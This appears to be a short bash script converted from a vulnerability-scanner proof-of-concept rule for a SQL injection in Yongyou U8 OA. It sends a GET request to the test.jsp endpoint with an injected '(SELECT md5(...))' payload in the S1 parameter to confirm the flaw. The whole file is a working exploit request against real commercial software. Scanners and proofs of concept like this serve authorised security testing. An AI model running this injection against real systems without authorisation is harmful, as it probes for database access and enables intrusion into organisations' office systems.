#!/bin/bash
# Converted from pocs\yongyou-u8-oa-sqli.yml

rand=$(( $RANDOM % (220000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/yyoa/common/js/menu/test.jsp?doType=101&S1=(SELECT%20md5($rand))"
